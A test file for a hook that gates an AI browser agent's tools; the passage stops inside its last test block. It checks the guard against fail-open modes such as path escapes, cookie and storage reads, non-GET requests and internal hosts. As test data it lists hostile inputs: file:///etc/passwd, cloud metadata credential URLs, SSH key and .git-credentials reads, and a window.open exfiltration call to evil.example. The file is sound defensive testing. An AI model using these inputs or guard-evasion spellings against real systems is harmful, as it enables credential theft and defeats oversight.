// browser-guard is the only gate on the browser agent's chrome-devtools tools:
// the agent's `tools` frontmatter does not filter inline MCP server tools. Each
// case below names a way the guard could fail open.
//
// Fail-open modes covered:
//  - a disallowed or unknown chrome tool passes (allowlist drift, prefix tricks)
//  - Read, Write or a tool's filePath escapes <tmp>/claude-browser/ (sibling
//    prefix, `..`, relative or `~` path, symlink, missing path, the dir itself)
//  - evaluate_script reads storage, sends a non-GET request, submits a form, or
//    loads source from disk
//  - navigation reaches a non-web scheme, injects an initScript, accepts a
//    "Leave site?" prompt, or opens a local or internal host without asking
//  - a browsee tool passes while the agent's Chrome is installed, or outside
//    the allowlist (tabs_list, login, run_script, settings, memory, routines)
//  - a browsee tool acts on a tab this run did not open, or on no tab
//  - a tab record is forged through Write, read from a malformed tab_open
//    result, or survives its tab_close
//  - navigate/tab_open/fetch_url reach a non-web scheme or a cloud metadata
//    host (IPv6-embedded spellings included), or a local host without asking
//  - the findings dir is a symlink, another user's, or readable by others
//  - a malformed payload (no tool name, garbage stdin) is allowed
//  - the process exits 0 where the decision was a block

import { describe, expect, test } from "bun:test";
import { chmodSync, mkdirSync, realpathSync, statSync, symlinkSync, writeFileSync } from "node:fs";
import { mkdtemp, readFile, rm } from "node:fs/promises";
import { tmpdir } from "node:os";
import { join, resolve } from "node:path";
import {
  AGENT_CHROME_MAC,
  ALLOWED_BROWSEE_TOOLS,
  ALLOWED_CHROME_TOOLS,
  browseeOffReason,
  type Decision,
  decide,
  findingsDir,
  type GuardContext,
  isInsideFindingsDir,
  isLocalHost,
  openedTab,
  ownsTab,
  recordTab,
  runTabsDir,
  secureFindingsDir,
  tabsDir,
} from "../src/hooks/browser-guard.ts";
import { parseFrontmatterStrict } from "../src/lib/frontmatter.ts";
import { spawnCapture } from "./support/proc.ts";

const ROOT = resolve(import.meta.dir, "..");
const HOOK = resolve(ROOT, "src", "hooks", "browser-guard.ts");
const HOME = resolve("/fake/home");
const FINDINGS = join(HOME, "claude-browser");
const chrome = (tool: string) => `mcp__chrome-devtools__${tool}`;
const browsee = (tool: string) => `mcp__browsee__${tool}`;

function expectBlock(d: Decision): void {
  expect(d.kind).toBe("block");
  if (d.kind !== "allow") expect(d.reason.startsWith("[Browser] ")).toBe(true);
}
function expectAsk(d: Decision): void {
  expect(d.kind).toBe("ask");
  if (d.kind !== "allow") expect(d.reason.startsWith("[Browser] ")).toBe(true);
}
const allowed = (tool: string, input: unknown) => decide(tool, input, HOME).kind === "allow";
const evalAllowed = (fn: string) =>
  allowed(chrome("evaluate_script"), { function: fn, dialogAction: "dismiss" });

describe("chrome tool allowlist", () => {
  const ALLOWED: Record<string, Record<string, unknown>> = {
    navigate_page: { type: "url", url: "https://example.com", handleBeforeUnload: "dismiss" },
    take_snapshot: {},
    take_screenshot: {},
    click: { uid: "1_2" },
    fill: { uid: "1_2", value: "search term" },
    type_text: { text: "query" },
    press_key: { key: "Enter" },
    evaluate_script: { function: "() => document.title", dialogAction: "dismiss" },
    list_pages: {},
    new_page: { url: "https://example.com" },
    select_page: { pageId: 1 },
    close_page: { pageId: 1 },
    wait_for: { text: ["Loaded"] },
  };

  test("the set holds exactly the 13 read tools", () => {
    expect([...ALLOWED_CHROME_TOOLS].sort()).toEqual(Object.keys(ALLOWED).sort());
  });

  for (const [tool, input] of Object.entries(ALLOWED)) {
    test(`${tool} with benign input is allowed`, () => {
      expect(decide(chrome(tool), input, HOME)).toEqual({ kind: "allow" });
    });
  }

  // Each one reaches outside reading: uploads, dialogs, styles, console, recording.
  for (const tool of [
    "upload_file",
    "drag",
    "fill_form",
    "hover",
    "handle_dialog",
    "lighthouse_audit",
    "get_css_styles",
    "list_console_messages",
    "screencast_start",
    "x",
    // Set lookup, not an object key or prefix match.
    "constructor",
    "toString",
    "",
    "NAVIGATE_PAGE",
    "navigate_page ",
  ]) {
    test(`${JSON.stringify(tool)} is blocked`, () => {
      expectBlock(decide(chrome(tool), {}, HOME));
    });
  }

  test("matches the chrome tools listed in agents/browser.md", async () => {
    const md = await readFile(join(ROOT, "agents", "browser.md"), "utf8");
    const { data } = parseFrontmatterStrict(md);
    const tools = (data as { tools: string[] }).tools;
    const listed = tools
      .filter((t) => t.startsWith("mcp__chrome-devtools__"))
      .map((t) => t.slice("mcp__chrome-devtools__".length));
    expect(listed.sort()).toEqual([...ALLOWED_CHROME_TOOLS].sort());
  });
});

// Browsee drives the user's own signed-in browser. The guard turns it on only
// when the agent's Chrome is missing, keeps the agent to its own tabs, and
// blocks login, scripts, settings, memory and routines.
const OPEN: GuardContext = { browseeOff: undefined, ownsTab: (tab) => tab === 3 };
const onBrowsee = (tool: string, input: unknown) => decide(browsee(tool), input, HOME, OPEN);

describe("browsee tool allowlist", () => {
  const ALLOWED: Record<string, Record<string, unknown>> = {
    tab_open: { url: "https://example.com" },
    tab_focus: { tab: 3 },
    tab_close: { tab: 3 },
    navigate: { tab: 3, url: "https://example.com/a" },
    go_back: { tab: 3 },
    go_forward: { tab: 3 },
    snapshot: { tab: 3 },
    read_page: { tab: 3 },
    query_page: { tab: 3, selector: "tr" },
    find_element: { tab: 3, role: "button", name: "Next" },
    screenshot: { tab: 3 },
    // wait_for's url is a pattern to match, not an address to open.
    wait_for: { tab: 3, url: "http://localhost*" },
    scroll: { tab: 3, dy: 400 },
    click: { tab: 3, ref: "@e12" },
    type_text: { tab: 3, ref: "@e4", text: "query" },
    press_key: { tab: 3, key: "Tab" },
    select_option: { tab: 3, ref: "@e9", label: "Last 28 days" },
    fetch_url: { url: "https://example.com/feed.json" },
  };
  const TAB_TOOLS = Object.keys(ALLOWED).filter((t) => t !== "tab_open" && t !== "fetch_url");

  test("the set holds exactly the 18 allowed tools", () => {
    expect([...ALLOWED_BROWSEE_TOOLS].sort()).toEqual(Object.keys(ALLOWED).sort());
  });

  for (const [tool, input] of Object.entries(ALLOWED)) {
    test(`${tool} with benign input on an owned tab is allowed`, () => {
      expect(onBrowsee(tool, input)).toEqual({ kind: "allow" });
    });
  }

  for (const tool of [
    // tabs_list shows the URL and title of every tab the user has open.
    "tabs_list",
    "login",
    "run_script",
    "batch",
    "settings_change",
    "memory_read",
    "memory_write",
    "memory_append",
    "memory_list",
    "memory_search",
    "routine_create",
    "routine_update",
    "routine_list",
    "routine_get",
    "network_start",
    "network_read",
    "network_stop",
    "extension_action",
    "extension_command",
    "extensions_list",
    "skill_load",
    "skills_list",
    "ask_user",
    "hand_to_user",
    "submit_feedback",
    "constructor",
    "",
    "NAVIGATE",
    "navigate ",
  ]) {
    test(`${JSON.stringify(tool)} is blocked`, () => {
      expectBlock(onBrowsee(tool, { tab: 3 }));
    });
  }

  test("matches agents/browser.md: tools, server reference, and both hook matchers", async () => {
    const md = await readFile(join(ROOT, "agents", "browser.md"), "utf8");
    const { data } = parseFrontmatterStrict(md);
    const fm = data as {
      tools: string[];
      mcpServers: unknown[];
      hooks: {
        PreToolUse: Array<{ matcher: string }>;
        PostToolUse: Array<{ matcher: string; hooks: Array<{ command: string }> }>;
      };
    };
    const listed = fm.tools
      .filter((t) => t.startsWith("mcp__browsee__"))
      .map((t) => t.slice("mcp__browsee__".length));
    expect(listed.sort()).toEqual([...ALLOWED_BROWSEE_TOOLS].sort());
    expect(fm.mcpServers).toContain("browsee");
    const pre = new RegExp(`^(?:${fm.hooks.PreToolUse[0]?.matcher})$`);
    expect(pre.test(browsee("login"))).toBe(true);
    expect(pre.test(browsee("navigate"))).toBe(true);
    expect(pre.test(chrome("upload_file"))).toBe(true);
    const post = fm.hooks.PostToolUse[0];
    const postRe = new RegExp(`^(?:${post?.matcher})$`);
    expect(postRe.test(browsee("tab_open"))).toBe(true);
    expect(postRe.test(browsee("tab_close"))).toBe(true);
    expect(postRe.test(browsee("navigate"))).toBe(false);
    expect(post?.hooks[0]?.command).toContain("browser-guard.ts");
  });

  describe("only when the agent's Chrome is missing", () => {
    const chromeHere = browseeOffReason("darwin", (p) => p === AGENT_CHROME_MAC);

    test("Chrome at the path chrome-devtools-mcp launches blocks every browsee tool", () => {
      expect(chromeHere).toBe("Chrome is installed; use the Chrome tools.");
      for (const [tool, input] of Object.entries(ALLOWED)) {
        const d = decide(browsee(tool), input, HOME, { ...OPEN, browseeOff: chromeHere });
        expectBlock(d);
        if (d.kind === "block") expect(d.reason).toContain("Chrome is installed");
      }
    });

    test("no Chrome on macOS turns browsee on", () => {
      expect(browseeOffReason("darwin", () => false)).toBeUndefined();
    });

    // chrome-devtools-mcp@1.11.0 never looks in ~/Applications, so a Chrome there
    // cannot start and browsee must stay the fallback.
    test("a Chrome only in ~/Applications does not count", () => {
      const home = "/Users/u/Applications/Google Chrome.app/Contents/MacOS/Google Chrome";
      expect(browseeOffReason("darwin", (p) => p === home)).toBeUndefined();
    });

    test("off macOS browsee is never the fallback", () => {
      for (const platform of ["linux", "win32"] as const) {
        expect(browseeOffReason(platform, () => false)).toContain("macOS only");
      }
    });

    test("without a context every browsee tool blocks", () => {
      expectBlock(decide(browsee("fetch_url"), { url: "https://example.com" }, HOME));
    });
  });

  describe("tab ownership", () => {
    for (const tool of TAB_TOOLS) {
      test(`${tool}: a tab this run did not open is blocked`, () => {
        expectBlock(onBrowsee(tool, { ...ALLOWED[tool], tab: 7 }));
      });

      test(`${tool}: a missing or malformed tab is blocked`, () => {
        for (const tab of [undefined, null, "3", -1, 3.5, Number.NaN]) {
          expectBlock(onBrowsee(tool, { ...ALLOWED[tool], tab }));
        }
      });
    }

    test("tab_open and fetch_url need no owned tab", () => {
      const none: GuardContext = { browseeOff: undefined, ownsTab: () => false };
      for (const tool of ["tab_open", "fetch_url"]) {
        expect(decide(browsee(tool), ALLOWED[tool], HOME, none)).toEqual({ kind: "allow" });
      }
    });
  });

  for (const tool of ["navigate", "tab_open", "fetch_url"]) {
    const call = (url: unknown) => onBrowsee(tool, { tab: 3, url });

    test(`${tool}: public http and https allowed`, () => {
      for (const url of ["https://example.com", "http://example.com:8080/a"]) {
        expect(call(url)).toEqual({ kind: "allow" });
      }
    });

    test(`${tool}: non-web schemes, credentials and a missing url blocked`, () => {
      for (const url of [
        "file:///etc/passwd",
        "javascript:alert(1)",
        "data:text/html,x",
        "chrome://settings",
        "browsee://settings",
        "https://dash.example.com@localhost/",
        "not a url",
        undefined,
        123,
      ]) {
        expectBlock(call(url));
      }
    });

    test(`${tool}: cloud metadata addresses blocked, not asked`, () => {
      for (const url of [
        "http://169.254.169.254/latest/meta-data",
        "http://169.254.170.2/v2/credentials",
        "http://100.100.100.200/latest/meta-data",
        "http://metadata.google.internal/computeMetadata/v1/",
        "http://METADATA.google.internal./",
        "http://metadata/computeMetadata/v1/",
        "http://[fd00:ec2::254]/latest/meta-data",
        "http://[::ffff:a9fe:a9fe]/latest/meta-data",
        "http://[::ffff:169.254.169.254]/latest/meta-data",
        "http://[::a9fe:a9fe]/",
        "http://[64:ff9b::a9fe:a9fe]/",
        "http://[::ffff:a9fe:aa02]/v2/credentials",
        "http://[::ffff:6464:64c8]/latest/meta-data",
      ]) {
        const d = call(url);
        expectBlock(d);
        if (d.kind === "block") expect(d.reason).toContain("cloud metadata address");
      }
    });

    test(`${tool}: local and internal hosts ask the user`, () => {
      for (const url of [
        "http://localhost:3000",
        "http://127.0.0.1",
        "http://192.168.1.1",
        "http://[::1]:3000",
        "http://myapp.local",
        "http://[::ffff:a9fe:1]/",
      ]) {
        expectAsk(call(url));
      }
    });
  }
});

describe("browsee tab records", () => {
  const PAYLOAD = { session_id: "sess-1", agent_id: "agent-a" };

  async function withBase(fn: (base: string) => void | Promise<void>) {
    const base = realpathSync(await mkdtemp(join(tmpdir(), "cc-browser-tabs-")));
    try {
      await fn(base);
    } finally {
      await rm(base, { recursive: true, force: true });
    }
  }

  test("the run dir is a sibling of the findings dir, keyed on session and agent", () => {
    expect(tabsDir(HOME)).toBe(join(HOME, "claude-browser-tabs"));
    expect(runTabsDir(HOME, PAYLOAD)).toBe(join(HOME, "claude-browser-tabs", "sess-1-agent-a"));
    expect(runTabsDir(HOME, { session_id: "sess-1" })).toBe(
      join(HOME, "claude-browser-tabs", "sess-1"),
    );
    expect(runTabsDir(HOME, { session_id: "../x", agent_id: "a/b" })).toBe(
      join(HOME, "claude-browser-tabs", "___x-a_b"),
    );
    for (const session_id of [undefined, "", 3]) {
      expect(runTabsDir(HOME, { session_id, agent_id: "a" })).toBeUndefined();
    }
  });

  // A forged record would let the agent act on one of the user's own tabs.
  test("Read and Write cannot reach the tab records", () => {
    const record = join(tabsDir(HOME), "sess-1-agent-a", "7");
    expectBlock(decide("Write", { file_path: record, content: "" }, HOME));
    expectBlock(decide("Read", { file_path: record }, HOME));
  });

  test("openedTab reads a string or text blocks, and nothing else", () => {
    expect(openedTab('{"tab":25}')).toBe(25);
    expect(openedTab([{ type: "text", text: '{"tab":25}' }])).toBe(25);
    expect(openedTab({ content: [{ type: "text", text: '{"tab":4}' }] })).toBe(4);
    for (const response of [
      undefined,
      null,
      25,
      { tab: 25 },
      "tab 25",
      '{"tab":"25"}',
      '{"tab":-1}',
      '{"tab":2.5}',
      '{"tabs":[25]}',
      [],
      [{ type: "image", data: "x" }],
      [
        { type: "text", text: '{"tab":1}' },
        { type: "text", text: '{"tab":2}' },
      ],
    ]) {
      expect(openedTab(response)).toBeUndefined();
    }
  });

  test("tab_open records the tab, tab_close gives it up, other tools record nothing", async () => {
    await withBase((base) => {
      const run = runTabsDir(base, PAYLOAD) ?? "";
      expect(ownsTab(run, 25)).toBe(false);
      recordTab(browsee("tab_open"), { url: "https://example.com" }, '{"tab":25}', run);
      recordTab(browsee("tab_open"), {}, [{ type: "text", text: '{"tab":26}' }], run);
      expect(ownsTab(run, 25)).toBe(true);
      expect(ownsTab(run, 26)).toBe(true);
      expect(ownsTab(run, 7)).toBe(false);
      // Another run in the same session owns nothing of this one's.
      expect(ownsTab(runTabsDir(base, { ...PAYLOAD, agent_id: "agent-b" }), 25)).toBe(false);

      recordTab(browsee("navigate"), { tab: 7 }, '{"tab":7}', run);
      expect(ownsTab(run, 7)).toBe(false);

      recordTab(browsee("tab_close"), { tab: 25 }, "closed", run);
      expect(ownsTab(run, 25)).toBe(false);
      expect(ownsTab(run, 26)).toBe(true);
    });
  });

  test("a missing run dir owns nothing", () => {
    expect(ownsTab(undefined, 25)).toBe(false);
    expect(ownsTab(join(HOME, "nowhere"), 25)).toBe(false);
  });
});

describe("findings directory", () => {
  test("findingsDir is <tmp>/claude-browser", () => {
    expect(findingsDir(HOME)).toBe(FINDINGS);
  });

  test("isInsideFindingsDir accepts absolute files under it only", () => {
    expect(isInsideFindingsDir(join(FINDINGS, "a.md"), HOME)).toBe(true);
    expect(isInsideFindingsDir(join(FINDINGS, "job", "01.md"), HOME)).toBe(true);
    expect(isInsideFindingsDir("~/claude-browser/a.md", HOME)).toBe(false);
    expect(isInsideFindingsDir("claude-browser/a.md", HOME)).toBe(false);
  });

  test("a symlink inside the dir cannot point a write outside it", async () => {
    const base = realpathSync(await mkdtemp(join(tmpdir(), "cc-browser-guard-")));
    try {
      mkdirSync(findingsDir(base));
      symlinkSync(join(base, "outside"), join(findingsDir(base), "link"));
      mkdirSync(join(base, "outside"));
      expect(isInsideFindingsDir(join(findingsDir(base), "link", "a.md"), base)).toBe(false);
      expect(isInsideFindingsDir(join(findingsDir(base), "real.md"), base)).toBe(true);
    } finally {
      await rm(base, { recursive: true, force: true });
    }
  });

  test("a dangling symlink inside the dir is rejected", async () => {
    const base = realpathSync(await mkdtemp(join(tmpdir(), "cc-browser-guard-")));
    try {
      mkdirSync(findingsDir(base));
      symlinkSync(join(base, "nofile"), join(findingsDir(base), "dangling"));
      expect(isInsideFindingsDir(join(findingsDir(base), "dangling"), base)).toBe(false);
      expect(isInsideFindingsDir(join(findingsDir(base), "dangling", "x.md"), base)).toBe(false);
    } finally {
      await rm(base, { recursive: true, force: true });
    }
  });

  test("isInsideFindingsDir rejects the dir itself, siblings, and escapes", () => {
    expect(isInsideFindingsDir(FINDINGS, HOME)).toBe(false);
    expect(isInsideFindingsDir(`${FINDINGS}/`, HOME)).toBe(false);
    expect(isInsideFindingsDir(join(HOME, "claude-browser-x", "a.md"), HOME)).toBe(false);
    expect(isInsideFindingsDir(`${FINDINGS}/../x`, HOME)).toBe(false);
    expect(isInsideFindingsDir(`${FINDINGS}/a/../../x`, HOME)).toBe(false);
    expect(isInsideFindingsDir("~", HOME)).toBe(false);
  });
});

describe("Write", () => {
  test("allowed inside the findings dir", () => {
    expect(decide("Write", { file_path: join(FINDINGS, "job-01.md") }, HOME)).toEqual({
      kind: "allow",
    });
  });

  for (const filePath of [
    "/tmp/x",
    join(HOME, "claude-browser-x", "a.md"),
    "~/claude-browser/a.md",
    `${FINDINGS}/../x`,
    "a.md",
    "claude-browser/a.md",
    "",
    FINDINGS,
    join(HOME, ".claude", "settings.json"),
  ]) {
    test(`blocked for ${JSON.stringify(filePath)}`, () => {
      expectBlock(decide("Write", { file_path: filePath }, HOME));
    });
  }

  test("blocked for missing or non-string file_path", () => {
    expectBlock(decide("Write", {}, HOME));
    expectBlock(decide("Write", { file_path: 42 }, HOME));
    expectBlock(decide("Write", { file_path: [join(FINDINGS, "a.md")] }, HOME));
    expectBlock(decide("Write", { path: join(FINDINGS, "a.md") }, HOME));
  });

  test("Read allowed only inside the findings dir", () => {
    expect(allowed("Read", { file_path: join(FINDINGS, "a.md") })).toBe(true);
    for (const file_path of [
      "/etc/hosts",
      "~/.ssh/id_ed25519",
      `${FINDINGS}/../../.git-credentials`,
    ]) {
      expectBlock(decide("Read", { file_path }, HOME));
    }
    expectBlock(decide("Read", {}, HOME));
  });
});

describe("filePath on chrome tools", () => {
  for (const tool of ["take_screenshot", "take_snapshot", "evaluate_script", "click"]) {
    const base =
      tool === "evaluate_script"
        ? { function: "() => document.title", dialogAction: "dismiss" }
        : {};
    test(`${tool}: filePath inside the findings dir allowed`, () => {
      expect(allowed(chrome(tool), { ...base, filePath: join(FINDINGS, "shot.png") })).toBe(true);
    });
    test(`${tool}: filePath outside blocked`, () => {
      for (const filePath of [
        "/tmp/shot.png",
        "shot.png",
        `${FINDINGS}/../shot.png`,
        "~/claude-browser/shot.png",
        "claude-browser/shot.png",
        "",
        null,
      ]) {
        expectBlock(decide(chrome(tool), { ...base, filePath }, HOME));
      }
    });
  }
});

describe("evaluate_script", () => {
  test("plain DOM reads and GET fetches allowed", () => {
    for (const fn of [
      "() => document.title",
      "() => document.querySelector('h1').textContent",
      "() => [...document.querySelectorAll('td')].map((c) => c.innerText)",
      "() => fetch('/api/x').then((r) => r.json())",
      "() => fetch('/api/x', { method: 'GET' })",
      "() => fetch('/api/x', { method: \"GET\" })",
      // Lowercase get is still a GET; the case-insensitive lookahead must not block it.
      "() => fetch('/api/x', { method: 'get' })",
    ]) {
      expect(evalAllowed(fn)).toBe(true);
    }
  });

  test("cookie and storage access blocked", () => {
    for (const fn of [
      "() => document.cookie",
      "() => localStorage.getItem('t')",
      "() => window.localStorage.length",
      "() => sessionStorage.getItem('t')",
      "() => indexedDB.databases()",
      "() => window.indexedDB.open('x')",
      "() => caches.keys()",
      "() => globalThis.caches.keys()",
      "() => self['caches']",
      "() => cookieStore.getAll()",
    ]) {
      expectBlock(decide(chrome("evaluate_script"), { function: fn }, HOME));
    }
  });

  test("non-GET fetch init blocked across quoting and casing", () => {
    for (const fn of [
      "() => fetch('/a', { method: 'POST' })",
      '() => fetch("/a", { method: "PUT" })',
      "() => fetch('/a', { method: `DELETE` })",
      "() => fetch('/a', {method:'post'})",
      "() => fetch('/a', { method : \"Delete\" })",
      "() => fetch('/a', { method: 'PATCH' })",
      "() => new Request('/a', { method: 'POST' })",
      // A verb that merely starts with GET is not GET.
      "() => fetch('/a', { method: 'GETX' })",
    ]) {
      expectBlock(decide(chrome("evaluate_script"), { function: fn }, HOME));
    }
  });

  test("XHR non-GET open, beacons, and form submits blocked", () => {
    for (const fn of [
      "() => { const x = new XMLHttpRequest(); x.open('POST', '/a'); x.send(); }",
      "() => { const x = new XMLHttpRequest(); x.open( \"put\" , '/a'); }",
      "() => navigator.sendBeacon('/a', 'x')",
      "() => document.forms[0].submit()",
      "() => document.forms[0].submit ()",
      "() => document.querySelector('form').requestSubmit()",
    ]) {
      expectBlock(decide(chrome("evaluate_script"), { function: fn }, HOME));
    }
  });

  test("sourcePath blocked even with an inline function", () => {
    expectBlock(
      decide(
        chrome("evaluate_script"),
        { function: "() => document.title", sourcePath: "/tmp/x.js" },
        HOME,
      ),
    );
    expectBlock(decide(chrome("evaluate_script"), { sourcePath: "/tmp/x.js" }, HOME));
  });

  test("missing or non-string function blocked", () => {
    expectBlock(decide(chrome("evaluate_script"), {}, HOME));
    expectBlock(decide(chrome("evaluate_script"), { function: 1 }, HOME));
    expectBlock(decide(chrome("evaluate_script"), { function: null }, HOME));
    expectBlock(decide(chrome("evaluate_script"), { function: ["() => 1"] }, HOME));
  });

  const bypass = (label: string, fns: string[]) =>
    test(label, () => {
      for (const fn of fns) expectBlock(decide(chrome("evaluate_script"), { function: fn }, HOME));
    });
  const read = (label: string, fns: string[]) =>
    test(label, () => {
      for (const fn of fns) {
        expect(
          decide(chrome("evaluate_script"), { function: fn, dialogAction: "dismiss" }, HOME),
        ).toEqual({
          kind: "allow",
        });
      }
    });
  test("location writes blocked, location reads allowed", () => {
    const run = (fn: string) =>
      decide(chrome("evaluate_script"), { function: fn, dialogAction: "dismiss" }, HOME);
    for (const fn of [
      "() => { location = 'http://localhost:3000' }",
      "() => { window.location.href = 'http://10.0.0.1' }",
      "() => location . assign('http://127.0.0.1')",
      "() => document.location.replace('http://intranet')",
    ]) {
      expectBlock(run(fn));
    }
    for (const fn of [
      "() => location.href",
      "() => location.href === 'https://example.com/'",
      "() => ({ path: location.pathname })",
    ]) {
      expect(run(fn)).toEqual({ kind: "allow" });
    }
  });
  read("ordinary DOM reads and GET fetches stay allowed", [
    "() => document.querySelector('input[type=submit]')?.value",
    "() => fetch('/api', { method: 'GET', cache: 'no-store' }).then((r) => r.json())",
    '() => fetch("/api", {"method":"GET"})',
    "function () { return document.title; }",
    "() => [...document.querySelectorAll('td')].map((td) => td.textContent)",
  ]);
  // A variable verb cannot be told from 'GET' in source, so XHR is blocked outright; fetch covers reads.
  bypass("XHR is blocked even for GET", [
    "() => { const x = new XMLHttpRequest(); x.open('GET', '/a'); }",
  ]);
  bypass("window.open is blocked", ["() => window.open('https://evil.example/?d=1')"]);
  bypass("quoted method key is blocked", [
    "() => fetch('/a', {'method': 'POST'})",
    '() => fetch("/a", {"method":"POST"})',
  ]);
  bypass("method from a variable or shorthand is blocked", [
    "() => { const method = 'POST'; return fetch('/a', { method }); }",
    "() => fetch('/a', { method: m })",
  ]);
  bypass("XHR open with a variable verb is blocked", [
    "() => { const x = new XMLHttpRequest(); x.open(verb, '/a'); }",
  ]);
  bypass("bracket or concatenated storage access is blocked", [
    "() => window['local' + 'Storage'].getItem('t')",
    "() => document['cookie']",
    "() => document['coo' + 'kie']",
  ]);
  bypass("indirect form submit is blocked", [
    "() => document.forms[0]['submit']()",
    "() => HTMLFormElement.prototype.submit.call(document.forms[0])",
  ]);
  bypass("WebSocket send and dynamic code evaluation are blocked", [
    "() => new WebSocket('wss://x').send('y')",
    "() => eval(atob('Zm9v'))",
    "() => new Function('return 1')()",
  ]);
});

describe("navigate_page and new_page", () => {
  // navigate_page must dismiss "Leave site?" prompts; new_page has no such field.
  const nav = (tool: string, input: Record<string, unknown>) =>
    decide(
      chrome(tool),
      tool === "navigate_page" ? { handleBeforeUnload: "dismiss", ...input } : input,
      HOME,
    );

  for (const tool of ["navigate_page", "new_page"]) {
    test(`${tool}: public http and https allowed`, () => {
      for (const url of [
        "https://example.com",
        "http://example.com:8080/a",
        "HTTPS://EXAMPLE.COM",
      ]) {
        expect(nav(tool, { url })).toEqual({ kind: "allow" });
      }
    });

    test(`${tool}: local and internal hosts ask the user`, () => {
      for (const url of [
        "http://localhost:3000",
        "http://LOCALHOST.:3000",
        "http://app.localhost",
        "http://127.0.0.1",
        "http://127.1",
        "http://2130706433",
        "http://0x7f.0.0.1",
        "http://0.0.0.0",
        "http://10.0.0.5",
        "http://172.16.0.1",
        "http://172.31.255.255",
        "http://192.168.1.1",
        "http://169.254.169.254/latest/meta-data",
        "http://100.64.0.1",
        "http://[::1]:3000",
        "http://[::]",
        "http://[::ffff:127.0.0.1]",
        "http://[fd00::1]",
        "http://[fe80::1]",
        "http://[fc00::1]",
        "http://[febf::1]",
        "http://[fec0::1]",
        "http://[::ffff:10.0.0.1]",
        "http://[::ffff:169.254.169.254]",
        "http://[::127.0.0.1]",
        "http://[::ffff:0:127.0.0.1]",
        "http://[64:ff9b::10.0.0.5]",
        "http://[64:ff9b:1::a00:5]",
        "http://0177.0.0.1",
        "http://127.0.0.1.",
        "http://localhost..",
        "http://127.0.0.1..",
        "http://192.0.0.192",
        "http://198.18.0.1",
        "http://224.0.0.1",
        "http://255.255.255.255",
        "http://localhost.localdomain",
        "http://myapp.test",
        "http://100.127.255.255",
        "http://intranet",
        "http://printer.local",
        "http://db.internal",
        "http://router.lan",
        "http://nas.home.arpa",
      ]) {
        const d = nav(tool, { url });
        expectAsk(d);
        if (d.kind === "ask") expect(d.reason).toContain("local or internal address");
      }
    });

    test(`${tool}: hosts that only look local stay allowed`, () => {
      for (const url of [
        "http://172.32.0.1",
        "http://192.169.0.1",
        "http://11.0.0.1",
        "http://localhost.example.com",
        "http://[2001:db8::1]",
        "http://[::ffff:8.8.8.8]",
        "http://[64:ff9b::8.8.8.8]",
        "http://100.63.255.255",
        "http://100.128.0.0",
        "http://172.15.255.255",
        "http://169.253.0.1",
        "http://192.167.0.1",
        "http://192.0.1.1",
        "http://198.20.0.1",
        "http://223.255.255.255",
      ]) {
        expect(nav(tool, { url })).toEqual({ kind: "allow" });
      }
    });

    test(`${tool}: non-web schemes blocked`, () => {
      for (const url of [
        "file:///etc/passwd",
        "javascript:alert(1)",
        "data:text/html,<p>x</p>",
        "chrome://settings",
        "chrome-extension://abc/index.html",
        "view-source:https://example.com",
        "blob:https://example.com/uuid",
        "about:blank",
        "ftp://example.com",
        "not a url",
        "",
      ]) {
        expectBlock(nav(tool, { url }));
      }
    });

    test(`${tool}: non-string url blocked`, () => {
      expectBlock(nav(tool, { url: 1 }));
      expectBlock(nav(tool, { url: null }));
      expectBlock(nav(tool, { url: { href: "https://example.com" } }));
    });

    test(`${tool}: URLs with a username or password blocked`, () => {
      for (const url of [
        "http://dash.example.com@localhost/",
        "https://user:pass@example.com/",
        "https://:pass@example.com/",
      ]) {
        expectBlock(nav(tool, { url }));
      }
    });

    test(`${tool}: initScript blocked, whatever its value`, () => {
      for (const initScript of ["() => {}", "", null]) {
        expectBlock(nav(tool, { url: "https://example.com", initScript }));
      }
    });

    test(`${tool}: initScript blocks before a local URL asks`, () => {
      expectBlock(nav(tool, { url: "http://localhost", initScript: "() => {}" }));
    });
  }

  test("navigate_page reload, back and forward without a url allowed", () => {
    for (const type of ["reload", "back", "forward"]) {
      expect(nav("navigate_page", { type })).toEqual({ kind: "allow" });
    }
  });

  test("navigate_page blocks unless handleBeforeUnload is dismiss", () => {
    for (const handleBeforeUnload of [undefined, "accept", "Dismiss", 1]) {
      for (const input of [{ url: "https://example.com" }, { type: "reload" }]) {
        expectBlock(decide(chrome("navigate_page"), { ...input, handleBeforeUnload }, HOME));
      }
    }
  });

  test("a bad beforeunload setting blocks before a local URL asks", () => {
    expectBlock(decide(chrome("navigate_page"), { url: "http://localhost" }, HOME));
  });
});

describe("isLocalHost", () => {
  test("matches parsed hostnames, not raw strings", () => {
    expect(isLocalHost(new URL("http://0x7f.1").hostname)).toBe(true);
    // The raw spelling is a public-looking name: callers must pass URL.hostname.
    expect(isLocalHost("0x7f.1")).toBe(false);
    expect(isLocalHost("example.com")).toBe(false);
  });
});

describe("secureFindingsDir", () => {
  // Windows synthesizes mode bits from file attributes, so 0o700 never reads back.
  test.skipIf(process.platform === "win32")(
    "creates the dir owner-only and tightens an open one",
    async () => {
      const base = realpathSync(await mkdtemp(join(tmpdir(), "cc-browser-dir-")));
      try {
        expect(secureFindingsDir(base)).toBeUndefined();
        expect(statSync(findingsDir(base)).mode & 0o777).toBe(0o700);
        chmodSync(findingsDir(base), 0o777);
        expect(secureFindingsDir(base)).toBeUndefined();
        expect(statSync(findingsDir(base)).mode & 0o777).toBe(0o700);
      } finally {
        await rm(base, { recursive: true, force: true });
      }
    },
  );

  test("refuses a symlink or a file in its place", async () => {
    const base = realpathSync(await mkdtemp(join(tmpdir(), "cc-browser-dir-")));
    try {
      mkdirSync(join(base, "elsewhere"));
      symlinkSync(join(base, "elsewhere"), findingsDir(base));
      expect(secureFindingsDir(base)).toContain("is not a directory");
      await rm(findingsDir(base));
      writeFileSync(findingsDir(base), "x");
      expect(() => secureFindingsDir(base)).toThrow();
    } finally {
      await rm(base, { recursive: true, force: true });
    }
  });
});

describe("malformed payloads", () => {
  for (const toolName of [undefined, null, 123, "", {}, ["Write"]]) {
    test(`tool_name ${JSON.stringify(toolName)} blocked`, () => {
      expectBlock(decide(toolName, { file_path: join(FINDINGS, "a.md") }, HOME));
    });
  }

  // A non-object tool_input is checked as `{}`: tools that need a field block,
  // tools with nothing to check stay allowed.
  for (const input of [null, undefined, "x", 1, [join(FINDINGS, "a.md")]]) {
    test(`tool_input ${JSON.stringify(input)}: Write and evaluate_script blocked`, () => {
      expectBlock(decide("Write", input, HOME));
      expectBlock(decide(chrome("evaluate_script"), input, HOME));
      expectBlock(decide(chrome("upload_file"), input, HOME));
    });
  }
});

describe("as a process", () => {
  async function run(stdin: string) {
    const home = realpathSync(await mkdtemp(join(tmpdir(), "cc-browser-guard-")));
